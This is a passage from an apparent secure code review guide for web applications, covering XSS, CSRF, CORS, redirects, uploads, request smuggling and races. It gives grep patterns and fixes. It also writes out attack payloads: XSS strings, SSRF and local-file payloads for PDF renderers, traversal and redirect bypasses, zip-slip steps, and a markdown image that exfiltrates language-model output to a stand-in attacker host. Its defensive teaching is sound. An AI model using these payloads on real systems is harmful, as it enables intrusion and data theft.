# Web frontend, middleware and edge

**Load when:** the target renders HTML (server templates or SPA), sets HTTP headers or cookies, sits behind a CDN, reverse proxy or load balancer, accepts file uploads or file paths, handles money or limited resources (races), uses cryptography, or when reviewing error handling and logging. Pair it with access-control-and-apis.md and authn-sessions-tokens.md.

## Grep first (run from the repo root; confirm each hit in the section named)
```bash
rg -n '\.innerHTML *=|\.outerHTML *=|insertAdjacentHTML|document\.write|dangerouslySetInnerHTML|v-html|bypassSecurityTrust|\{@html|\|safe\b|mark_safe|html_safe|Html\.Raw|th:utext|template\.HTML\(|render_template_string\(|\{!! ' .   # §1. For each hit, open the function that BUILDS the HTML: is escaping its first step? Text from a model: are image addresses checked as well as links?
rg -n 'DOMPurify\.sanitize\(.*(ADD_TAGS|ADD_ATTR|ALLOW_UNKNOWN_PROTOCOLS|ALLOWED_URI_REGEXP)' .                 # §1 widened sanitizer
rg -n 'csrf_exempt|csrf\(\)\.disable|csrf: *false|verify_authenticity_token|IgnoreAntiforgeryToken' .        # §3
rg -n -i -e 'text/plain|x-www-form-urlencoded|type:\s*["\x27]\*/\*|get_json\(\s*force|x-http-method(-override)?|methodOverride|["\x27]_method["\x27]' -g '!*.md' -g '!*lock*' .   # §3 JSON APIs that also parse form or text bodies, or let a header or field change the method: reachable by a cross-site form
rg -n -i -e 'Cache-Control|s-maxage|stale-while-revalidate|proxy_cache|CacheControl|cache_page|@Cacheable|ResponseCache|expires_in|cdn-cache-control|surrogate-control' -g '!*.md' -g '!*lock*' .   # §12 where cache headers and cache rules are set: do authenticated responses say no-store or private?
rg -n -e "(?i)Access-Control-Allow-Origin['\"],\s*[a-zA-Z_]\w*\s*\)" -e "(?i)Access-Control-Allow-Credentials['\"],\s*['\"]?true" -e 'origin: *(true|\*)|CORS_ALLOW_ALL_ORIGINS|AllowAnyOrigin|endsWith\(.*origin' .   # §4 (header names in any case: Node code usually writes them lower-case)
rg -n 'redirect\(.*(req\.|request\.|params)|window\.location *= *.*(params|search|hash)' .                     # §7
rg -n -i -e '\b(next|target|dest|return_?to|redirect_?(to|url)?|goto|continue)\w*\s*=\s*.*(req|request|query|args|params|searchParams)\b' -e 'redirect\(\s*\w+\s*[,)]' .   # §7 target read into a variable first, then redirected
rg -n -i -e '(send_header|add_header|setHeader|set_header|writeHead|header)\(\s*["\x27](Location|Set-Cookie|Content-Disposition|Content-Type|Content-Security-Policy)' -e '["\x27](Location|Set-Cookie|Content-Disposition)["\x27]\s*[,:\]]' -e 'Content-Disposition["\x27]?\s*[,:]\s*["\x27]?inline' .   # §2, §5, §7, §10 hand-written response headers: no framework sets cookie flags, nosniff or attachment for you
rg -n -i -e '(secure|httponly)["\x27]?\s*[=:]\s*[^,\n]*(env|debug|prod|config|settings)' -e '(secure|httponly)\s*["\x27]?\s*(if|\?|&&)\s' -e '\b(if|unless)\b[^\n]{0,80}(env|debug|prod)[^\n]{0,80}(secure|httponly)' .   # §5 cookie flag set only when an environment/debug/config value says so (authn-sessions-tokens.md §8)
rg -n "addEventListener\(['\"]message|postMessage\(.*['\"]\*['\"]" .                                         # §8
rg -n 'sendFile\(|send_file\(|res\.download\(|os\.path\.join\(.*request|filepath\.Join\(.*r\.|extractall\(|ZipInputStream|AdmZip|unzipper' .   # §10
rg -n '_\.(merge|defaultsDeep|set)\(|[$]\.extend\( *true|deepmerge|deep-extend|Object\.assign\(\w+, *req\.' .  # §14a
rg -n 'puppeteer|playwright|wkhtmltopdf|weasyprint|pdfkit|html-pdf' .                                         # §1 PDF renderers
rg -n 'csv\.writer|fputcsv|json2csv|unparse\(|CSVPrinter|exceljs|openpyxl' .                                  # §14b
rg -n 'ECB|Math\.random\(|verify *= *False|rejectUnauthorized: *false|InsecureSkipVerify: *true|createCipher\(' .   # §15
rg -n 'except *(Exception)?:\s*(pass|return True)|catch *\([^)]*\) *\{\s*\}|DEBUG *= *True|stack: *err\.stack|res\.(send|json)\(err\)' .   # §16
rg -n -U -i -e 'catch[^{\n]*\{[^}]{0,200}(allow\w*|ok|valid|authori[sz]ed|safe|pass\w*)["\x27]?\s*[:=]\s*true' -e 'catch[^{\n]*\{\s*\n?\s*(return\s+true|next\(\))' -e 'except[^\n]*:\s*\n[^\n]*\n?[^\n]*return\s+True' .   # §16 a check that answers "allowed" when it throws (fail open), including `catch {` with no binding and bodies on the next line
rg -n -i '\b(console|logger|log)\.(log|info|debug|warn|error)\(.*(password|secret|token|authorization)' .   # §16
```

Labels: A05:2025 Injection incl. XSS (A03:2021); A02:2025 Misconfiguration (A05:2021); A01:2025 for CORS, open redirect and path traversal; A04:2025 Crypto (A02:2021); A06 Insecure Design (races); A08 Integrity (SRI); A09 Logging and Alerting; **A10:2025 Mishandling of Exceptional Conditions** (new). CWE-79, 352 (#3 in 2025), 22, 601, 434, 444, 942, 1021, 362/367, 327/329/330/338, 209, 117, 532, 636, 703/754/755. ASVS `v5.0.0`: V1, V3, V5, V11, V12, V16.

Frameworks escape by default, so **most real XSS goes through a named opt-out API**. Grep the escape hatches, then check whether user data reaches them unsanitized.

---

## 1. XSS: stored, reflected, DOM

**Exploit.** Stored: a comment, profile name, filename, markdown or SVG upload runs script for every viewer (session or token theft, actions as the victim, keylogging). Reflected: `?q=<script>` echoed into the page. DOM: client JS reads `location.hash`/`search`, `postMessage` data, `document.referrer` or `window.name` and writes it to a sink. Payloads that survive naive filters: `<img src=x onerror=...>`, `<svg onload>`, `javascript:` URLs in `href`, attribute breakouts `" autofocus onfocus=`, and template-injection payloads `{{constructor.constructor('alert(1)')()}}` in client-side template engines.

**Sinks (grep).**
```
rg -n "\.innerHTML *=|\.outerHTML *=|insertAdjacentHTML|document\.write(ln)?\(|\beval\(|new Function\(|setTimeout\(['\"\`]|setInterval\(['\"\`]|\.html\(|[$]\(.*\+|createContextualFragment|srcdoc *=" .
rg -n "dangerouslySetInnerHTML|v-html|bypassSecurityTrust(Html|Script|Url|ResourceUrl|Style)|\[innerHTML\]|ElementRef.*nativeElement|\{@html|\|safe\b|mark_safe|\{% *autoescape +off|\{!! |<%==|raw\(|html_safe|Html\.Raw|th:utext|template\.HTML\(|text/template|render_template_string\(|Markup\(" .
rg -n "href=\{|:href=|\[href\]=|location(\.href)? *=|window\.open\(|\.src *=.*(location|search|hash|params)" .
```
**Fix.**
- Prefer `textContent`, framework interpolation (`{value}`, `{{ value }}`), and `setAttribute` on safe attributes.
- Encode for the context: HTML body, attribute, JS string, URL and CSS each need different encoding. Don't interpolate user data into `<script>` blocks; use a JSON data island (`<script type="application/json">` with `<` escaped) and `JSON.parse`.
- When HTML is required, use DOMPurify (client) or a maintained allowlist sanitizer (server: `bleach` is deprecated, so verify current alternatives such as `nh3`; Java OWASP HTML Sanitizer). Sanitize as close to the sink as possible.
- URLs: allow only `http:`, `https:`, `mailto:`. Parse with `new URL()` and check `.protocol`.
- Go: `html/template`, never `text/template` for HTML. Flask: never `render_template_string(user_input)` (SSTI → RCE).
```jsx
// VULNERABLE
<div dangerouslySetInnerHTML={{ __html: comment.body }} />
<a href={user.website}>site</a>                               // javascript:alert(1)
// FIXED
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(comment.body) }} />
const safe = (u => { try { return ['http:','https:'].includes(new URL(u).protocol) ? u : '#'; } catch { return '#'; } })(user.website);
<a href={safe} rel="noopener noreferrer">site</a>
```
Markdown renderers: disable raw HTML (`html: false` in markdown-it; `sanitize` or rehype-sanitize), and check the link and image schemes they allow.

**Helpers that build HTML.** The sink is often harmless to look at: `dangerouslySetInnerHTML={{ __html: formatNote(text) }}`. Open `formatNote` and look for escaping as its **first** step, before it adds its own tags (line breaks, links, highlights). Escaping afterwards, or only in one branch, is stored XSS. If the text comes from a language model, also check whether the result can contain an image: the browser loads an image address without a click, so `![x](https://evil.example/?d=<data>)` sends data out. Allow images only from a fixed list of hosts, and treat links the same way (llm-and-ai-apps.md §2).

**DOMPurify pitfalls (each is a finding when user data flows through).**
- Config widens the allowlist: `ADD_TAGS: ['script'|'iframe']`, `ADD_ATTR: ['onclick'...]`, `ALLOWED_URI_REGEXP` that admits `javascript:`, `ALLOW_UNKNOWN_PROTOCOLS: true`, `WHOLE_DOCUMENT`/`FORCE_BODY` changes without review, hooks (`addHook`) that re-add attributes.
- **Mutating after sanitizing** (string replace, markdown/template processing, `innerHTML` of a different context such as inside `<svg>`/`<math>`/`<noscript>`/`<textarea>`) re-opens mutation XSS: sanitize last, insert immediately.
- Server-side DOMPurify on `jsdom`/`linkedom`: the DOM implementation must match browser parsing; outdated versions have had bypasses. Keep DOMPurify current (check its advisories).
- Sanitized HTML used in a *template* context (Angular/Vue/handlebars) can still trigger template injection: `SAFE_FOR_TEMPLATES: true` or don't mix.
- `RETURN_TRUSTED_TYPE` with a Trusted Types policy is the clean way to combine with §2.

**SVG uploads.** SVG is XML that can carry `<script>`, `on*` handlers, `<foreignObject>` HTML and external entity references. Served inline from your origin (`Content-Type: image/svg+xml`, or opened directly) it is stored XSS; via `<img src>` scripts don't run. Fix: convert to PNG server-side, or sanitize with an SVG profile (`DOMPurify.sanitize(svg, {USE_PROFILES: {svg: true, svgFilters: true}})`), and serve user files from a sandbox domain with `Content-Disposition: attachment` and `Content-Security-Policy: default-src 'none'; style-src 'unsafe-inline'; sandbox`.

**Server-side HTML in emails and PDFs.** User fields interpolated into HTML email templates (unescaped `{{{name}}}`, `|safe`) enable phishing content and, in webmail that renders it, XSS. HTML-to-PDF/image renderers (headless Chrome/Puppeteer/Playwright, wkhtmltopdf, WeasyPrint, Prince) execute or fetch whatever the HTML says. Attacker steps: 1) put `<iframe src="file:///etc/passwd">`, `<img src="http://169.254.169.254/latest/meta-data/">` or `<script>fetch('http://internal/')...</script>` in an invoice note or profile name; 2) trigger "Download PDF"; 3) read the local file or metadata in the rendered PDF. Fix: escape template variables (auto-escaping engines, no triple-stash); render PDFs from escaped templates with JavaScript disabled, no `file://`, network access blocked or limited to an allowlist (request interception in Puppeteer/Playwright; `--disable-local-file-access`-style options in wkhtmltopdf, verify per tool), in a sandboxed container without cloud credentials (SSRF rules in access-control-and-apis.md §8).

## 2. Content Security Policy (strict) and Trusted Types

**Exploit avoided.** CSP limits what injected markup can execute. Allowlist-based CSPs (`script-src 'self' cdn.example.com`) are usually bypassable through JSONP or old Angular on allowed hosts. `'unsafe-inline'` voids the protection.

**Recommended (OWASP), sent as a header:**
```
Content-Security-Policy: script-src 'nonce-{RANDOM}' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; report-uri https://example.com/csp-reports; report-to csp
Reporting-Endpoints: csp="https://example.com/csp-reports"
```
Add `require-trusted-types-for 'script'` once the app is Trusted-Types-clean (roll it out in Report-Only first). For old browsers you may append `https: 'unsafe-inline'` to `script-src`: browsers that support nonces/`'strict-dynamic'` ignore both, so this is not the `'unsafe-inline'` finding below.
Hash-based variant for static pages: `script-src 'sha256-...' 'strict-dynamic'`. Rules:
- The nonce is ≥128 bits from a CSPRNG and **fresh per response**. A static or cached nonce is a finding.
- `frame-ancestors` is ignored in `<meta>` and does not fall back to `default-src`.
- Send `report-uri` alongside `report-to` for older browsers (`report-uri` is deprecated). Roll out with `Content-Security-Policy-Report-Only` first.
- **Trusted Types** (`require-trusted-types-for 'script'`) makes DOM sinks reject plain strings. Shipped in Chromium since 83; Safari and Firefox support arrived later (verify current versions and Baseline status before relying on it for non-Chromium users). Create policies centrally (`trustedTypes.createPolicy('default', { createHTML: s => DOMPurify.sanitize(s) })`).

**Indicators.** `'unsafe-inline'` (without a nonce/hash) or `'unsafe-eval'` in `script-src`; `*`, `data:` or `https:` in `script-src`; no `object-src`/`base-uri`; CSP only in `<meta>`; a nonce constant in config; no CSP at all on an app with user content.

## 3. CSRF (CWE-352, #3 in CWE Top 25 2025)

**Exploit.** A cross-site form or `fetch` with cookies triggers state changes (email change, transfer, admin action). GET endpoints that change state are exploitable even under `SameSite=Lax`. Login CSRF logs the victim into the attacker's account. XSS defeats every CSRF control.

**Indicators.**
```
rg -n "csrf_exempt|@csrf\.exempt|csrf\(\)\.disable|csrf\(csrf *-> *csrf\.disable|csrf: *false|skip_before_action :verify_authenticity_token|protect_from_forgery.*null_session|withNoXsrfProtection|VerifyCsrfToken.*except|IgnoreAntiforgeryToken|app\.(get|all)\(.*(delete|update|transfer|change)" .
```
**Fix (layered).**
1. **Fetch Metadata** as the primary check: for non-safe methods accept only `Sec-Fetch-Site: same-origin` (and `none`, a user-typed navigation); reject `cross-site`, and `same-site` too unless you deliberately trust sibling subdomains. Fall back to an exact `Origin` (then `Referer`) match for older browsers. Never allowlist `Origin: null`. Add `Vary: Sec-Fetch-Site, Origin`. Go 1.25+ ships `http.CrossOriginProtection`.
   ```js
   const SAFE = new Set(['GET','HEAD','OPTIONS']);
   app.use((req, res, next) => {
     if (SAFE.has(req.method)) return next();
     const site = req.get('Sec-Fetch-Site'), origin = req.get('Origin');
     if (site) return (site === 'same-origin' || site === 'none') ? next() : res.sendStatus(403);
     if (origin) return ALLOWED.has(origin) ? next() : res.sendStatus(403);   // exact match; 'null' never allowed
     next();   // neither header (very old client): rely on the token from step 2
   });
   ```
2. Tokens: a synchronizer token (stateful), or a **signed** double-submit for stateless apps (HMAC-SHA-256 over session ID + random value with a server secret, length-prefixed, constant-time compare, sent in a header or field). Naive double-submit (cookie == header) can be forged by anyone who can write cookies from a sibling subdomain.
3. `SameSite=Lax/Strict` is defence in depth only, because sibling subdomains are same-site.
4. Never change state on GET. Use a pre-session token for login forms, then rotate the session after login.
`csrf.disable()` is acceptable only for APIs that use no ambient credentials (no cookies, bearer header only). Verify that before dismissing.

**Cookie-authenticated JSON APIs.** "It only accepts JSON, and a form cannot send JSON" is true only if the server enforces it. Check each of these:
- The handler parses the body whatever the `Content-Type` says (`get_json(force=True)`, a JSON parser registered for `*/*`, `JSON.parse` on a text body). A cross-site form with `enctype="text/plain"` and a field named `{"amount":100,"x":"` with value `"}` produces a valid JSON body, with cookies and no preflight.
- The framework binds form fields and JSON to the same handler or DTO, so a plain form post works.
- A method-override header or `_method` field turns an allowed POST or GET into PUT or DELETE (access-control-and-apis.md §15).
- State-changing GET routes, including GraphQL queries over GET (access-control-and-apis.md §11).
- CORS reflects the origin with credentials (§4), so the preflight for a real JSON request succeeds anyway.
- `SameSite=None` on the session cookie, or reliance on the browser default.
Require `Content-Type: application/json` exactly (415 otherwise) and still apply the Fetch Metadata or token check above. A required custom header (`X-Requested-With`) forces a preflight but only helps while CORS stays strict.

## 4. CORS misconfiguration (CWE-942)

**Exploit.** The server reflects any `Origin` into `Access-Control-Allow-Origin` with `Access-Control-Allow-Credentials: true`, so `evil.com` reads authenticated API responses. A suffix or regex check (`endsWith('example.com')` matches `evilexample.com`; an unescaped `.` in `^https://app.example.com$` matches `appXexample.com`; a missing `$` matches `example.com.evil.net`). `null` allowed: a sandboxed iframe sends `Origin: null`. Trusting all subdomains means one XSS on any subdomain owns the API.

**Indicators.**
```
rg -n "Access-Control-Allow-Origin.*(req\.headers\.origin|request\.headers\[.origin|getHeader\(.Origin)|origin: *(true|\*|\(origin, *cb\) *=> *cb\(null, *true\))|allowedOriginPatterns|CORS_ORIGIN_ALLOW_ALL *= *True|CORS_ALLOW_ALL_ORIGINS|AllowAnyOrigin\(\).*AllowCredentials|endsWith\(.*origin|origin.*\.match\(|'null'" .
rg -n -e "Access-Control-Allow-Origin['\"],\s*[a-zA-Z_]\w*\s*\)" -e "Access-Control-Allow-Credentials['\"],\s*['\"]?true" .   # header set from a variable (reflected origin) + credentials
```
**Fix.** Compare against an exact-match allowlist `Set`. Add `Vary: Origin`. Never combine `*` with credentials (browsers block it, but reflecting is worse). Don't allow `null`. Keep CORS off on endpoints that don't need it. CORS is not authorization; server-side checks still apply.
```js
const ALLOWED = new Set(['https://app.example.com']);
app.use(cors({ origin: (o, cb) => cb(null, !!o && ALLOWED.has(o)), credentials: true }));
```

## 5. Security headers (OWASP HTTP Headers CS)

| Header | Value |
|---|---|
| Strict-Transport-Security | `max-age=63072000; includeSubDomains; preload` (submit to the preload list only when all subdomains are HTTPS) |
| Content-Security-Policy | strict policy above |
| X-Content-Type-Options | `nosniff` |
| X-Frame-Options | `DENY` (legacy; CSP `frame-ancestors` is preferred) |
| Referrer-Policy | `strict-origin-when-cross-origin` (`no-referrer` on pages with tokens in the URL) |
| Permissions-Policy | `geolocation=(), camera=(), microphone=()` (extend as needed) |
| Cross-Origin-Opener-Policy | `same-origin` |
| Cross-Origin-Resource-Policy | `same-site` (or `same-origin`) |
| Cross-Origin-Embedder-Policy | `require-corp` only if you need cross-origin isolation; it can break embeds (`credentialless` is softer) |
| X-XSS-Protection | `0` (or omit; the legacy auditor introduced bugs) |
| Cache-Control | `no-store` on sensitive responses; `private` on user-specific ones (`no-cache` still stores) |
| Clear-Site-Data | `"cache","cookies","storage"` on logout |
| Remove | `X-Powered-By`, `X-AspNet-Version`, `X-AspNetMvc-Version`; make `Server` non-informative |

Indicators: no Helmet or equivalent middleware (`helmet()`, Django `SecurityMiddleware` + `SECURE_*` settings, Spring `headers()`), `app.disable('x-powered-by')` missing, HSTS on HTTP responses only, or headers set only on some routes.

**Cookies and headers that depend on the environment.** Cookie flags (`Secure`, `HttpOnly`, `SameSite`), HSTS or CSP that are added only when an environment, debug or config value says "production" are a finding unless the default is secure: the flag is on unless explicitly disabled for local development. Check what the response looks like with the variable unset. Fix verification: a test with the variable unset (and with an unexpected value) asserts the flags on `Set-Cookie`. Detail: authn-sessions-tokens.md §8.

## 6. Clickjacking (CWE-1021)

**Exploit.** The attacker frames a sensitive page (settings, payments, OAuth consent) under a decoy UI and tricks the user into clicking. **Fix:** `Content-Security-Policy: frame-ancestors 'none'` (or `'self'`/an explicit list) plus `X-Frame-Options: DENY`. JS frame-busting is not a control.

## 7. Open redirects (CWE-601)

**Exploit.** `/login?next=https://evil.com` makes phishing look legitimate and chains into OAuth code or token theft (see authn-sessions-tokens.md). Bypasses: `//evil.com`, `/\evil.com`, `https:evil.com`, `%2F%2Fevil.com`, `https://app.example.com@evil.com`, whitespace and control characters.

**Indicators.** `redirect(request.args['next'])`, `res.redirect(req.query.url)`, `return Redirect(returnUrl)`, `header("Location: ".$_GET[...])`, `window.location = params.get('r')`.

**Fix.** Map IDs to fixed destinations, or allow only relative paths: they must start with a single `/`, not `//` or `/\`, and contain no scheme. Parse against the app origin and compare the origin. Use framework helpers (`url_has_allowed_host_and_scheme` in Django, `Url.IsLocalUrl` / `LocalRedirect` in ASP.NET Core).
```python
def safe_next(nxt: str | None) -> str:
    # relative path only; browsers treat a backslash as "/" and strip tab/CR/LF, so reject them outright
    if not nxt or not nxt.startswith("/") or nxt.startswith("//") or any(c in nxt for c in "\\\t\r\n"):
        return "/"
    return nxt
```

## 8. postMessage and client storage

**Exploit.** A `message` listener without an origin check accepts commands or HTML from any window (leading to DOM XSS or actions). `postMessage(secret, '*')` leaks tokens to whatever origin occupies the target window. `localStorage` tokens are stolen by any XSS. PII in `localStorage` persists on shared devices.

**Indicators.** `addEventListener('message'` with no `event.origin` comparison, or with `indexOf`/`includes` checks; `postMessage(.*, ['"]\*['"])`; `localStorage.setItem(` with tokens or PII.

**Fix.** `if (e.origin !== 'https://app.example.com') return;` (exact match), validate the schema of `e.data`, never write it to HTML sinks, and send with an explicit target origin. Keep secrets out of web storage (HttpOnly cookies or a BFF). Steps and tests: playbook §74. The sample was run in Node with a fake window:
```js
const APP = 'https://app.example.com';
const ACTIONS = new Set(['resize', 'open-page']);
window.addEventListener('message', (event) => {
  if (event.origin !== APP || event.source !== frame.contentWindow) return;   // exact origin AND the window you opened
  const { type, height, page } = Object(event.data);
  if (!ACTIONS.has(type)) return;
  if (type === 'resize' && Number.isInteger(height) && height > 0 && height < 5000) frame.style.height = `${height}px`;
  if (type === 'open-page' && Object.hasOwn(PAGES, page)) location.assign(PAGES[page]);   // a name from your own list, never a URL from the message
});
frame.contentWindow.postMessage({ type: 'ready' }, APP);                      // never '*'
```

## 9. SRI and third-party scripts (PCI DSS 6.4.3 / 11.6.1)

**Exploit.** A compromised CDN, analytics or tag-manager script skims payment forms (Magecart). CSP does not stop a compromised script from an allowed origin.

**Fix.** `<script src="https://cdn.example/lib@1.2.3/x.js" integrity="sha384-..." crossorigin="anonymous">` for versioned static assets. SRI doesn't work for dynamically changing URLs, so self-host those or isolate them in an iframe. On payment pages, PCI DSS 4.0.1 **6.4.3** requires an inventory of every script with authorization and integrity assurance plus a written justification, and **11.6.1** requires tamper detection on scripts and security headers (both mandatory since 31 Mar 2025). Code review can check SRI, CSP and the inventory, but it cannot satisfy 11.6.1's runtime detection; report that as a manual or process item. Prefer hosted payment fields or iframes from the PSP. SAQ A scope differs, so verify with the assessor.

**Indicators.** `<script src="https://` without `integrity`; tag managers on checkout pages; `document.createElement('script')` with remote URLs.

## 10. File uploads (CWE-434) and path traversal (CWE-22)

**Upload exploits.** A web shell (`.php`, `.jsp`, `.aspx`) lands in the webroot. SVG/HTML uploads served inline become stored XSS. Polyglots. Content-Type spoofing. Zip-slip on extraction (`../../app/config`). Zip bombs. ImageMagick/Ghostscript/ExifTool parser exploits. Overwrites via user-chosen names. XXE in DOCX/XLSX/SVG.

**Fix.** Allowlist extensions and check magic bytes. Generate random storage names. Store outside the webroot or in object storage. Cap size and count. Serve from a separate sandbox domain with `Content-Disposition: attachment`, `X-Content-Type-Options: nosniff` and a restrictive CSP. Re-encode images. Scan if required. Sandbox the parsers. When extracting archives, validate each entry's resolved path and cap the total uncompressed size and entry count.

**Decode first, then check, then use exactly that value.** A check on the raw text is worthless when a later step decodes it: `..%2f`, `%252e%252e/`, full-width dots or a double slash pass the filter and become `../` afterwards. For paths: decode once, build the absolute path, check it against the allowed folder, open that same path. For URLs: parse once, check scheme and host of the parsed result, and request that same object, not the original string. Refuse input that still contains an encoded separator after decoding.

**Zip slip exploit.** 1) Build an archive whose entry is named `../../../app/views/index.ejs` (or an absolute path, or a symlink entry pointing at `/etc` followed by a file written "inside" it). 2) Upload it to any import/theme/plugin/backup feature. 3) The extractor writes outside the target directory: overwritten templates or code give RCE, overwritten `authorized_keys`/cron give a shell. `tarfile.extractall()` without a filter, `ZipFile.extractall` in old Pythons, Java `ZipInputStream` + `new File(dest, entry.getName())`, Go `filepath.Join(dest, f.Name)`, Node `adm-zip`/`unzipper` with unchecked names.
```python
import tarfile, zipfile
from pathlib import Path
dest = Path(dest_dir).resolve()
with tarfile.open(path) as tf:
    tf.extractall(dest, filter="data")        # Python 3.12+ (backported to 3.8.17+/3.9.17+/3.10.12+/3.11.4+): blocks ../, absolute, links outside, devices
with zipfile.ZipFile(path) as zf:
    total = 0
    for info in zf.infolist():
        target = (dest / info.filename).resolve()
        if not target.is_relative_to(dest): raise ValueError("zip slip")
        total += info.file_size
        if total > 500_000_000 or len(zf.infolist()) > 10_000: raise ValueError("too large")   # declared sizes can lie: also cap bytes while streaming
        zf.extract(info, dest)
```
```java
Path target = dest.resolve(entry.getName()).normalize();
if (!target.startsWith(dest)) throw new IOException("zip slip");   // dest = Paths.get(dir).toRealPath()
```

**Path traversal exploit.** `?file=../../../../etc/passwd`, encoded (`%2e%2e%2f`), double-encoded (`%252e`), `..\` on Windows, absolute paths (`/etc/passwd`, `C:\`), null bytes in older runtimes. Note that `os.path.join(base, "/etc/passwd")` and `path.join`/`Path.resolve` with absolute inputs discard the base.

**Indicators.**
```
rg -n "open\(.*(request|req\.|params|args)|send_file\(|sendFile\(|res\.download\(|readFile(Sync)?\(.*req\.|File\(.*getParameter|Paths\.get\(.*request|os\.path\.join\(.*request|filepath\.Join\(.*r\.(URL|Form)|file_get_contents\([$]_|include\([$]_|zipfile|ZipInputStream|extractall\(" .
```
**Fix.** Canonicalize, then check the prefix:
```python
p = (BASE / name).resolve()
if not p.is_relative_to(BASE.resolve()): abort(400)   # Python 3.9+
```
```js
const BASE = fs.realpathSync('/srv/files');                       // absolute, symlinks resolved
const p = path.resolve(BASE, name);
if (!p.startsWith(BASE + path.sep)) return res.sendStatus(400);   // keep the trailing sep
// path.resolve does not follow symlinks: if users can create links under BASE, also check fs.realpathSync(p)
```
Better still, map IDs to files and never accept paths. Go 1.24+ has `os.Root` for traversal-safe access (verify availability in the target's Go version).

## 11. HTTP request smuggling / desync (CWE-444)

**Exploit.** The front end (CDN, LB, proxy) and the back end disagree on where a request ends. Variants: CL.TE, TE.CL, TE.TE (obfuscated `Transfer-Encoding`), H2→H1 downgrade (H2.CL/H2.TE, CRLF in H2 headers), CL.0 and client-side desync. The attacker prefixes the next user's request to hijack responses, steal cookies, bypass front-end auth, or poison caches. **2025 research** ("HTTP/1.1 Must Die", Kettle, Black Hat USA / DEF CON 33) added **0.CL** and **Expect-header** desyncs (one variant is CVE-2025-32094; verify) and argues that HTTP/1.1 between proxies is inherently unsafe.

**Code and config indicators.** Custom proxies or HTTP parsers. Apps that act on both `Content-Length` and `Transfer-Encoding`. Keep-alive upstream over HTTP/1.1 behind a CDN. Old HAProxy/nginx/Envoy/Node versions (check advisories). Servers that ignore the body on endpoints they think take no body.

**Fix.** Use **HTTP/2 end-to-end** to the origin (no downgrade). If you must downgrade, reject CR/LF in headers, colons in header names and spaces in methods. The front end normalizes ambiguous requests; the back end rejects ambiguity (both CL and TE, duplicate CL, malformed chunking) and closes the connection. Never assume a request has no body. Close connections on server errors. Keep proxy and server versions patched. Mostly infrastructure: report it with a "verify with deployment config" note when only code is available.

**Hop-by-hop header trust at gateways.** A client can list any header name in `Connection:` (`Connection: close, X-Forwarded-For`, `Connection: X-Authenticated-User`); a compliant proxy then deletes that header before forwarding. If the back end treats a missing header as "trusted internal caller", or the header carried the identity or client address the gateway added, the client has removed a security control. Back ends must fail closed when an expected gateway header is absent, and gateways should refuse `Connection` values that name headers they rely on. More on gateway and service trust: access-control-and-apis.md §14.

## 12. Cache poisoning and web cache deception

**Deception exploit.** The victim is lured to `/account/profile/x.css` (or `/account;x.css` in Spring, `%23`, `%3f`, `..%2f` normalization). The cache keys on the static extension and stores the victim's private page, and the attacker then fetches it. **Poisoning exploit:** an unkeyed input (`X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Original-URL`, query params excluded from the key, a fat GET body) changes the response, and the poisoned version is cached for everyone (XSS, redirects, DoS).

**Fix.** Send `Cache-Control: no-store, private` on every dynamic or authenticated response. Make sure CDN rules don't override origin headers. Enable the Content-Type vs extension check where the CDN offers it. Keep path parsing consistent between cache and origin. Don't reflect unkeyed headers. Strict routing: no wildcard path suffixes on sensitive routes. Indicators: catch-all routes (`/account/**`), `X-Forwarded-Host` used in URLs, missing cache headers on authenticated responses.

**APIs.** JSON APIs are cached too: a CDN rule such as "cache `/api/*` for 60 s", a framework cache decorator on a handler whose output depends on the caller, or a shared cache that ignores the `Authorization` header in its key will serve one user's response to the next. For every row in the API inventory table (access-control-and-apis.md §1a) that needs authentication, the response must carry `Cache-Control: no-store` (or `private`), and any server-side cache key must include the user or tenant. Proof: request the same URL as user A and then as user B through the cache; B never gets A's body. Fix: playbook §59, recipe 20.

## 13. Host header attacks

**Exploit.** Password-reset link poisoning, cache poisoning, routing to internal vhosts, and SSRF-like access via absolute-URI requests. **Indicators.** `req.headers.host`, `request.get_host()`, `$_SERVER['HTTP_HOST']`, `X-Forwarded-Host` used to build URLs; `ALLOWED_HOSTS = ['*']`; framework `trust proxy` set to `true` for all hops. **Fix:** a configured canonical base URL, a Host allowlist (Django `ALLOWED_HOSTS`, ASP.NET `AllowedHosts`), and trusting forwarded headers only from known proxy IPs.

## 14. Business logic and race conditions (CWE-362/367/841)

**Exploit.** Limit-overrun races: a coupon redeemed 20 times, a double withdrawal, or gift-card balance reused, by firing parallel requests. HTTP/2 **single-packet attacks** make the timing reliable. TOCTOU: check the balance, then deduct in a separate statement. Client-sent price, quantity, discount or role values. Negative quantities. Skipped workflow steps. Integer overflow in totals. Replayed payment callbacks.

**Indicators.** Read-modify-write without a transaction or lock (`x = get(); if x.bal >= amt: x.bal -= amt; save(x)`). `price`/`total`/`discount` read from the request body. Missing unique constraints on redemption tables. Webhooks processed without dedup.

**Fix.**
```sql
-- atomic conditional update; check rows affected == 1
UPDATE accounts SET balance = balance - :amt WHERE id = :id AND balance >= :amt;
-- one-time use enforced by the DB
CREATE UNIQUE INDEX one_redemption ON redemptions(coupon_id, user_id);
```
Also: `SELECT ... FOR UPDATE` inside a transaction, or the right isolation level with serialization-failure retries. Use **idempotency keys** for payment and order APIs: store the key + request hash + response under a unique constraint, return the stored response on retry, and reject the same key with a different body. Recompute prices server-side. Validate state transitions with an explicit state machine. Validate quantity ranges. Test with parallel requests (Burp/Turbo Intruder single-packet, or a test harness using `asyncio.gather` / `Promise.all`).

**An outside service in the middle (reserve, call, settle).** Playbook §32 explains the steps. The sample was run with SQLite and a fake provider (`FOR UPDATE` left out there; keep it for PostgreSQL and MySQL). `db`, `provider` and `Refused` are yours; a unique constraint on `request_key` stops two parallel requests with one key.
```python
def refund(db, provider, payment_id, amount, request_key):
    with db.transaction():                       # 1. reserve: lock the payment, count every refund that has not failed
        row = db.one("SELECT payment_id, amount, state FROM refunds WHERE request_key = ?", request_key)
        if row is None:
            paid = db.one("SELECT amount FROM payments WHERE id = ? FOR UPDATE", payment_id)["amount"]
            used = db.one("SELECT COALESCE(SUM(amount), 0) AS n FROM refunds WHERE payment_id = ? AND state <> 'failed'", payment_id)["n"]
            if amount <= 0 or used + amount > paid:
                raise Refused("more than what is left")
            row = db.insert("refunds", payment_id=payment_id, amount=amount, request_key=request_key, state="pending")
        elif (row["payment_id"], row["amount"]) != (payment_id, amount):
            raise Refused("this key was used for another refund")
    if row["state"] != "pending":
        return row["state"]
    try:                                         # 2. call, outside any transaction, with the stored key
